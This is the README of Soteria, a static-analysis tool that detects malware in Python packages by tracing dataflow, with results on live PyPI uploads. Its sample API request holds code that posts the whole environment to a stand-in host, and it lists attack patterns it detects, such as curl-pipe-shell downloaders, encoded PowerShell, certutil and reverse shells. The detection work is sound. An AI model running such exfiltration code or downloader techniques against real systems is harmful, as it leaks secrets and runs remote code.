# Soteria

[![CI](https://github.com/manu-j3400/Soteria/actions/workflows/ci.yml/badge.svg)](https://github.com/manu-j3400/Soteria/actions/workflows/ci.yml)
[![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg)](LICENSE)

**Soteria finds malware in Python code by tracing where data goes.** It follows
values from sources (a network response, the whole environment, a credential
file, a base64 decoder) to sinks (`exec`, a shell, an outbound request) and
flags code only when that flow is actually there, with the line it happens on.

It also lists ordinary security issues (SQL injection, weak crypto, hardcoded
secrets) as things to review, but those never make code "malicious" on their own.

🔗 **Live:** [trysoteria.live](https://trysoteria.live) · **API:** [a-c-i-d-1.onrender.com](https://a-c-i-d-1.onrender.com)

---

## Results on real PyPI uploads

The detection rules were built and measured on real PyPI traffic, not on a
curated dataset. Full method and numbers: [`backend/eval_pypi/RESULTS.md`](backend/eval_pypi/RESULTS.md).

**Live held-out run** (Oct 19–20, 2026; rules frozen before collection): 1,593
releases downloaded within minutes of publish.

| Detector | Releases flagged | Malware caught | Precision |
|---|---|---|---|
| AST classifier (the old ML model) | 99.4% | 2 | ~0.02% |
| **Dataflow rules (strong)** | **2.1% (20)** | **2** | **5.7% (raw 2 of 20)** |

Both true positives were live malware: `pyyi` 2.5.0, a re-upload of a payload
PyPI had already removed (base64 + gzip from a remote server, then `exec`),
which was not yet in OSV or Datadog and was reported to PyPI; and `asurion`
99.0.0, a dependency-confusion package. Known misses (`memories-core`,
`hx-depconf-canary`) are documented in the results file.

**Evasion handling (v5, Dec 2026).** On the Datadog malware corpus (2,406
packages with Python code), strong detection went from 46.6% to 64.3%, and a
second pass (aliased imports, raw-socket exfiltration, cookie stealers,
encrypted payloads, import-time fingerprinting) took it to 70.4%, and a third
(wallet zip-and-upload stealers, marshal / decrypt chains, obfuscator output)
to **73.6%**,
with no new false alarms on the 6,322 PyPI-week releases the new rules could
touch. Hidden base64/zlib payloads, escaped `eval` chains, request-catcher
beacons, install-time fingerprinting and commands assembled in variables are
now caught. A precision pass then cut the benign PyPI-week projects flagged
strong from 79 to 35 without losing any of that malware. These rules were built
by reading the misses and tuned on that week, so treat the numbers as
optimistic until the next live run; details in RESULTS.md.

That gap is why the ML model no longer decides anything: it learned that
"has imports" means malicious, and scoring per function guarantees a flag on
almost every real package. Its score is still reported as `ml_probability`.

---

## What a scan returns

```json
{
  "malicious": true,
  "risk_level": "CRITICAL",
  "reason": "Malicious behavior: remote code execution at line 9",
  "vulnerabilities": [{
    "line": 9, "severity": "CRITICAL", "pattern": "DATAFLOW:remote_code_exec",
    "description": "Remote code execution in run_payload(): Data downloaded from the network reaches exec/eval/compile.",
    "snippet": "exec(compile(blob, \"<p>\", \"exec\"))"
  }],
  "metadata": { "verdict_basis": "dataflow", "ml_probability": 0.1 }
}
```

**How the verdict is decided** (`backend/src/malware_verdict.py`):

| Evidence | Verdict | Risk |
|---|---|---|
| Strong dataflow finding (Python) | malicious | CRITICAL |
| Malware signature: reverse shell, credential-file theft, C2 framework (other languages) | malicious | CRITICAL |
| Noisy dataflow rule only (`decoded_exec`, `exfil_hostinfo`) | not malicious | HIGH |
| Pattern issues only | not malicious | up to HIGH |
| Nothing found | not malicious | LOW |

Findings: remote code / command execution, environment and credential
exfiltration, host beacons (hostname in a URL or DNS lookup), install-time
fingerprinting, request-catcher beacons, download-and-execute, shell
downloaders (`curl | sh`, `powershell -enc`, `certutil`), reverse shells,
hidden payloads (base64 / hex / zlib / reversed, decoded and analyzed),
escaped `eval` chains, and hidden shell commands. Taint is followed across
functions, including values passed as arguments (`backend/src/detector.py`,
built on `dataflow_rules_v4.py`). Nothing is executed; it is all static
analysis of the AST.

---

## Scope

- **Malware detection:** Python. This is what was measured.
- **Issue patterns:** ~820 hand-written patterns across Python, JavaScript /
  TypeScript, Java, Go, Rust, C/C++, C#, PHP, Ruby. These are review hints, not
  a measured detector.
- Snippets and single files. The PyPI evaluation scored whole packages; the
  same rules run per file here, so cross-file flows in a pasted snippet can be missed.

---

## Architecture

```
Frontend (React + Vite, Vercel) ──HTTPS──▶ API (Flask, middleware/app.py, Render)
       │                                         │
   Supabase auth                     backend/src/: dataflow rules, verdict,
                                     pattern db, entropy, tree-sitter parsing
```

- **API** (`middleware/app.py`): `/analyze`, `/batch-scan`, `/github-scan`,
  auth (own JWTs and verified Supabase tokens), scan history, rate limiting,
  result cache, webhooks for malicious scans.
- **Detection** (`backend/src/`): `malware_verdict.py`, `dataflow_rules_v4.py`,
  `vulnerability_db.py`, `entropy_profiler.py`, `treesitter_parser.py`.
- **Evaluation** (`backend/eval_pypi/`): PyPI / npm fetchers, scoring,
  precision with confidence intervals, label sheets, live collector.

---

## Quick start

```bash
pip install -r backend/requirements.txt
JWT_SECRET=$(python -c "import secrets;print(secrets.token_hex(32))") python -m middleware.app   # :5001

cd frontend && npm install && npm run dev                                                          # :5173
```

Frontend needs `VITE_SUPABASE_URL` and `VITE_SUPABASE_ANON_KEY` in
`frontend/.env.local`. API options are listed in `.env.example`
(`SUPABASE_URL` to accept website sign-ins, `TRUSTED_PROXY_COUNT`, GitHub OAuth).

```bash
curl -X POST https://a-c-i-d-1.onrender.com/analyze \
  -H "Content-Type: application/json" \
  -d '{"code": "import os, requests\nrequests.post(\"https://x.example\", json=dict(os.environ))"}'
```

## Tests

```bash
python -m pytest tests backend/tests          # API, auth, dataflow rules, detection benchmark
cd frontend && npx tsc --noEmit && npm run build
```

`tests/detection_samples.py` holds malicious, evasion and benign samples
modelled on the PyPI and Datadog findings, including benign shapes that fooled
earlier rule versions; `tests/test_detection_benchmark.py` requires every
malicious one to be flagged and no benign one to be called malicious, whatever
the ML score says.

Older research engines (honeypots, APT hunting, SNN profiler, Rust agents) and
the sales automation scripts live on the `experimental` branch.

## License

MIT, see [LICENSE](LICENSE).
